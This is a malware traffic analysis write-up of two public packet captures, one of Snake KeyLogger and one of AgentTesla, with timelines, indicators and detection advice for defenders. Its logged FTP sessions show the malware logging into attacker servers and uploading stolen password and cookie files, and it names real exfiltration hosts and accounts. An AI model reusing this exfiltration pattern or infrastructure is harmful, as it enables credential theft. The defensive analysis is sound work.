# Network traffic analysis: two keylogger infections that stole data over FTP

I took two public packet captures of real malware infections and worked out what
happened from the packets alone: which host was infected, what the malware did
first, where it sent the stolen data, and what was actually in the files it
uploaded. Both cases end the same way, with the stolen data pushed out over
plain FTP, which is the part that makes them easy to catch if anyone is watching
the firewall.

Everything below comes from the captures. The numbers are produced by
`analyze_pcap.py` in this repo, and the raw output of both runs is in `output/`.

---

## The captures

| | Case 1 | Case 2 |
|---|---|---|
| Published as | Snake KeyLogger | AgentTesla |
| Variant | "VIP Recovery" stealer, stub 4.4 | FTP exfiltration |
| Date | 2024-09-17 | 2024-12-04 |
| Size | 608,540 bytes | 56,400 bytes |
| Packets | 896 | 182 |
| Duration | 112.8 s | 1,212.5 s |
| Window (UTC) | 20:06:53 - 20:08:46 | 21:20:56 - 21:41:08 |

The two files, so you can check you have the same ones I analysed:

- `2024-09-17-Snake-KeyLogger-infection-FTP-exfil.pcap` -
  SHA-256 `76dba22cfae5a32d3a948f01d282f8edcfe2a5fd90763ac5972658ff25a82a43`
- `2024-12-04-AgentTesla-variant-using-FTP.pcap` -
  SHA-256 `346c76a023ef2bc5e31fd913fbcfd4c62bb26e1c4beaf0ef28b4a76f59235fa0`

Both are from [malware-traffic-analysis.net](https://www.malware-traffic-analysis.net/2024/index.html),
a site that publishes packet captures from real infections for training. The zip
archives there are password protected (`infected_YYYYMMDD`); the download links
and the password scheme are on the site. The captures are not in this repo
because they are not mine to redistribute - see **Reproduce** below to fetch them.

The "victim" in both cases is a lab machine, and the credentials in the stolen
files are fake. I redacted them anyway in `evidence/`, because a report should
not need the plaintext password to make its point.

---

## How I analysed them

I wrote a small Python tool, `analyze_pcap.py`, that reads a capture with
[scapy](https://scapy.net/) and rebuilds the TCP streams itself. It prints:

1. capture summary - packet count, time span, SHA-256
2. protocol mix and per-endpoint packet counts
3. DNS questions and the addresses they resolved to
4. HTTP requests and responses on port 80
5. TLS ClientHello details - the server name (SNI) and a JA3 fingerprint
6. FTP control sessions, rebuilt line by line, with every file transferred
7. extracted files written to an evidence folder, with SHA-256 per file
8. an indicator list (IPs, domains, user agents, JA3 hashes, file names)

Credentials are masked by default - `PASS` arguments come out as
`[redacted, 15 characters]`, and `--show-secrets` prints them in clear - so an
output file can be shared without leaking the passwords that were in the
capture.

The reason for writing a parser instead of only using Wireshark is that I wanted
the same numbers every run and a file I can diff, and I wanted to be able to
explain every field I quote. About 450 lines of Python, no magic.

---

## Case 1 - Snake KeyLogger, 17 September 2024

### The shape of the traffic

One internal host, `10.9.17.101`, talking to four external addresses in under
two minutes. 896 packets, 112.8 seconds.

| External address | What it is | Packets | Bytes |
|---|---|---|---|
| 158.101.44.242 | `checkip.dyndns.org` | 41 | 6,764 |
| 104.21.67.152 | `reallyfreegeoip.org` (Cloudflare) | 52 | 17,747 |
| 149.154.167.220 | `api.telegram.org` | 21 | 8,047 |
| 216.252.233.118 | `ftp.lifechangerscare.com` | 774 | 560,798 |

That last row is the one that matters: 560,798 of the 593,356 bytes on the wire
(94%) go to a single FTP server.

### Timeline

| Time (UTC) | What happened |
|---|---|
| 20:06:53.828 | DNS lookup for `checkip.dyndns.org` |
| 20:06:53.918 | `GET /` to `checkip.dyndns.org`, replies with the victim's public IP `173.166.146.112` |
| 20:06:53 - 20:07:05 | nine more `GET /` to the same host - ten requests in eleven seconds |
| 20:06:56.652 | DNS lookup for `reallyfreegeoip.org` |
| 20:06:56.733 | TLS session to `reallyfreegeoip.org` (13,443 bytes down) |
| 20:07:05.285 | DNS lookup for `api.telegram.org` |
| 20:07:05.580 | TLS session to `api.telegram.org` - 664 bytes up, 6,233 bytes down |
| 20:07:17.026 | DNS lookup for `ftp.lifechangerscare.com` |
| 20:07:18.672 | FTP login to `216.252.233.118` |
| 20:07:19.625 | upload: `DESKTOP-WIN11PC - Passwords ID - ZyiAEnXWZP962532508.txt`, 1,140 bytes |
| 20:07:21.679 | upload: `DESKTOP-WIN11PC - Cookies ID - ZyiAEnXWZP962532508.txt`, 516,737 bytes |
| 20:08:46.631 | capture ends |

### Stage by stage

**1. Finding out where it is.** The malware asked `checkip.dyndns.org` for the
public IP ten times in eleven seconds. The response is a tiny HTML page:

```
Current IP Address: 173.166.146.112
```

Every request carried the same user agent, and it is not a browser:

```
Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.2; .NET CLR1.0.3705;)
```

Internet Explorer 6 on Windows Server 2003, sent in 2024 by a machine whose
hostname is `DESKTOP-WIN11PC`. That string is hardcoded in the malware, and it is
one of the cheapest things to detect: no browser on a modern Windows box sends it.

**2. Geolocating itself.** Next it opened TLS to `reallyfreegeoip.org` and pulled
13 KB. The site returns a JSON document with country, city and coordinates for an
IP. That same geolocation ends up inside the stolen file header
(`Charleston / South Carolina / 32.7776, -79.9413`), which is how I know what
that session was for rather than guessing.

**3. A second channel.** Nine seconds in, it opened a TLS session to
`api.telegram.org` and sent 664 bytes. This is the interesting one. Telegram's
Bot API is a free, reliable, HTTPS-only service that anyone can create a bot on
in a minute, and it accepts file uploads. Malware uses it as a ready-made
command channel that looks like ordinary cloud traffic.

What I can say from the capture: the host contacted the Telegram Bot API and
uploaded 664 bytes. What I cannot say: the bot token, the chat ID, or what was in
the message, because the payload is inside TLS. A report that claims to know that
would be making it up.

**4. The exfiltration.** A minute later the host logged into an FTP server in
plaintext. The whole control conversation is readable:

```
S> 220---------- Welcome to Pure-FTPd [privsep] [TLS] ----------
C> USER chuks@lifechangerscare.com
S> 331 User chuks@lifechangerscare.com OK. Password required
C> PASS [redacted, 15 characters]
S> 230 OK. Current restricted directory is /
C> TYPE I
C> PASV
S> 227 Entering Passive Mode (216,252,233,118,220,27)
C> STOR DESKTOP-WIN11PC - Passwords ID - ZyiAEnXWZP962532508.txt
S> 150 Accepted data connection
S> 226 0.135 seconds (measured here), 8.28 Kbytes per second
C> PASV
S> 227 Entering Passive Mode (216,252,233,118,245,39)
C> STOR DESKTOP-WIN11PC - Cookies ID - ZyiAEnXWZP962532508.txt
S> 226 0.812 seconds (measured here), 0.61 Mbytes per second
```

Two files, 517,877 bytes total. Note what the file names give away without any
endpoint data: the hostname `DESKTOP-WIN11PC` and a build ID
`ZyiAEnXWZP962532508`. A file called `<hostname> - Passwords ID - <random>.txt`
appearing on an FTP server is not a backup.

**5. What was in the files.** Rebuilt from the data channel, the passwords file
is a 50-line dump. Its own header:

```
PW | user1 | VIP Recovery
PC Name:DESKTOP-WIN11PC
Date and Time: 9/17/2024 / 8:06:52 PM
Client IP: 173.166.146.112
Country Name: United States / Region Name: South Carolina / City: Charleston
Stub Version: 4.4
-------- / VIP Recovery \ --------
Recovered From: Outlook
URL: mx.win11rulez.academy
E-Mail: win11user1@win11rulez.academy
PSWD: [redacted, 18 characters]
```

"VIP Recovery", stub version 4.4, credentials recovered from Outlook, Edge and
Chrome. The cookies file is 516 KB of the same thing for browser sessions. This
is the evidence that ties the capture to the malware family the site names:
Snake KeyLogger's stealer module is branded "VIP Recovery".

### Indicators

| Type | Value |
|---|---|
| IP | `216.252.233.118` (FTP exfil) |
| IP | `158.101.44.242` (`checkip.dyndns.org`) |
| IP | `104.21.67.152` (`reallyfreegeoip.org`) |
| IP | `149.154.167.220` (`api.telegram.org`) |
| Domain | `ftp.lifechangerscare.com` |
| Domain | `checkip.dyndns.org`, `reallyfreegeoip.org`, `api.telegram.org` |
| User agent | `Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.2; .NET CLR1.0.3705;)` |
| JA3 (TLS to reallyfreegeoip.org) | `8fffe46776bf62f45716b436b6dbc131` |
| JA3 (TLS to api.telegram.org) | `6a5d235ee78c6aede6a61448b4e9ff1e` |
| File name pattern | `<HOSTNAME> - Passwords ID - <build>.txt`, `<HOSTNAME> - Cookies ID - <build>.txt` |

The two JA3 hashes are worth a note. JA3 fingerprints the TLS client by its
version, cipher list, extensions and curves, so two different hashes from one
host nine seconds apart mean two different TLS libraries were used. One process
does not usually switch its TLS stack mid-infection, and a browser uses one.
Two fingerprints in nine seconds is a strong sign that separate tools are
running on that host.

---

## Case 2 - AgentTesla, 4 December 2024

Same playbook, different implant, three months later. One host `10.12.4.101`,
182 packets over 20 minutes.

| Time (UTC) | What happened |
|---|---|
| 21:20:56.211 | DNS lookup for `api.ipify.org` |
| 21:20:56.260 | TLS to `api.ipify.org` - 446 bytes up, 3,453 bytes down |
| 21:21:02.333 | DNS lookup for `ftp.ercolina-usa.com` -> `192.254.225.136` |
| 21:21:02.692 | FTP login (`USER ben@ercolina-usa.com`) |
| 21:21:03.369 | upload `PW_gary.strickman-DESKTOP-VJCRXEB_2024_12_04_21_20_57.html` - 392 bytes |
| 21:21:04.392 | upload `CO_Chrome_Default.txt_gary.strickman-DESKTOP-VJCRXEB_...txt` - 23,904 bytes |
| 21:21:04.831 | upload `CO_Edge Chromium_Default.txt_gary.strickman-DESKTOP-VJCRXEB_...txt` - 11,559 bytes |
| 21:41:04 | upload `KL_gary.strickman-DESKTOP-VJCRXEB_2024_12_04_21_41_04.html` - 1,434 bytes |
| 21:41:07.760 | second FTP login with the same credentials |
| 21:41:08.689 | capture ends |

Four files, 37,289 bytes. No HTTP at all this time - the IP check went to
`api.ipify.org` over TLS instead of a plain HTTP page.

The uploaded files are small and readable. The first is a credential capture:

```
Time: 12/04/2024 21:20:57<br>User Name: gary.strickman<br>Computer Name: DESKTOP-VJCRXEB<br>
OSFullName: Microsoft Windows 11 Pro<br>CPU: Intel(R) Core(TM) i7-14700K CPU @ 3.40GHz<br>
RAM: 16383.05 MB<br>IP Address: 173.66.46.97<br><hr>
Host: https://strickman-enterprises.online/login.asp<br>
Username: garystrickman938475@gmail.com<br>Password: [redacted, 11 characters]<br>
Application: Edge Chromium
```

The last file is a keystroke log, one line per key with the window title, ending
in a Notepad window with a sentence typed out.

### What the second case adds

The 20-minute gap is the useful part. The implant checked in at 21:21, uploaded
what it had, waited, and came back at 21:41 with a fresh keylog and a new login.
That is a scheduled beacon, not a one-off. In a capture of 20 minutes you see one
cycle; on a real network you would see that rhythm repeat, which is exactly what
a periodic-connection alert is built for.

---

## What a defender should look for

All four of these would have caught both cases from logs I could see in the
capture, without any endpoint agent.

1. **Outbound FTP from a workstation.** TCP 21 outbound from a desktop is close
   to extinct in 2024 and both cases used it. Log every session and alert on
   `STOR` with a file name containing the hostname.
2. **IP and geo lookup services from a non-browser process.**
   `checkip.dyndns.org`, `api.ipify.org`, `reallyfreegeoip.org` are legitimate
   services that malware uses to orient itself. A workstation browser does not
   need any of them.
3. **`api.telegram.org` on a corporate network.** The TLS SNI is visible even
   though the payload is not. Unless the business runs Telegram bots, this is
   worth an alert.
4. **Upload/download asymmetry.** Case 1 sent 517,877 bytes to one FTP server and
   pulled about 33 KB across its other three destinations (both directions). One host, one destination,
   mostly outbound, is the shape of exfiltration.

Fingerprints help too: the fake IE6 user agent and the two JA3 hashes from one
host are both cheap to match, and neither changes often for a given malware
build.

---

## Limits

- **TLS hides the payload.** I can see that the host talked to
  `api.telegram.org` and how much it sent. I cannot see the bot token, the
  message, or the file. Anything more specific would be invented.
- **No endpoint data.** The capture says what left the machine, not which process
  sent it. Process attribution needs EDR or Sysmon, which this capture does not
  have.
- **Lab traffic, not a production network.** Both captures come from a controlled
  infection. A real network has DNS through internal resolvers, proxies,
  retransmissions and other noise that these captures do not.
- **The geo and host details are self-reported.** The city, coordinates and
  external IP in the stolen file headers are what the malware looked up and
  wrote down, not something independently verified.
- **Timestamps are UTC** as recorded in the captures, and the capture is a
  snapshot: Case 1 ends 84 seconds after the last FTP upload, Case 2 ends one
  second into its second FTP session.

---

## Reproduce

```bash
git clone https://github.com/youssefmansour-eg/network-traffic-analysis
cd network-traffic-analysis

python3 -m venv .venv && . .venv/bin/activate
pip install scapy

# fetch the captures (the archives are password protected by the site)
curl -O https://www.malware-traffic-analysis.net/2024/09/17/2024-09-17-Snake-KeyLogger-infection-FTP-exfil.pcap.zip
unzip -P infected_20240917 2024-09-17-Snake-KeyLogger-infection-FTP-exfil.pcap.zip
curl -O https://www.malware-traffic-analysis.net/2024/12/04/2024-12-04-AgentTesla-variant-using-FTP.pcap.zip
unzip -P infected_20241204 2024-12-04-AgentTesla-variant-using-FTP.pcap.zip

python3 analyze_pcap.py 2024-09-17-Snake-KeyLogger-infection-FTP-exfil.pcap
python3 analyze_pcap.py 2024-12-04-AgentTesla-variant-using-FTP.pcap --outdir evidence_agenttesla
```

The output should match `output/analysis_snakekeylogger.txt` and
`output/analysis_agenttesla.txt`. The SHA-256 of each capture is at the top of
its output file, so you can check you have the same file I analysed.

If you would rather look at the captures in Wireshark or tshark, the same facts
are one filter away:

```bash
tshark -r capture.pcap -q -z io,phs                       # protocol hierarchy
tshark -r capture.pcap -Y "dns.flags.response == 0" -T fields -e dns.qry.name
tshark -r capture.pcap -Y "ftp.request.command == STOR" -T fields -e ftp.request.arg
tshark -r capture.pcap -Y "tls.handshake.extensions_server_name" -T fields -e tls.handshake.extensions_server_name
```

---

## Files

| File | What it is |
|---|---|
| `analyze_pcap.py` | the analyser: stream rebuild, DNS, HTTP, TLS/JA3, FTP, indicators |
| `output/analysis_snakekeylogger.txt` | full output of the Case 1 run |
| `output/analysis_agenttesla.txt` | full output of the Case 2 run |
| `evidence/passwords_dump_redacted.txt` | the stolen password dump from Case 1, values redacted |
| `evidence/cookies_dump_excerpt_redacted.txt` | first lines of the 516 KB cookie dump from Case 1 |
| `evidence/pw_capture_excerpt_redacted.html` | the credential capture uploaded in Case 2 |
| `evidence/keylog_excerpt_redacted.html` | the keystroke log uploaded in Case 2 |
| `evidence/cookies_excerpt_redacted.txt` | cookie file format from Case 2 |

## Credit

Captures and malware identification: Brad Duncan, malware-traffic-analysis.net.
The analysis, the tool and the write-up are mine. Youssef Mansour, December 2026.
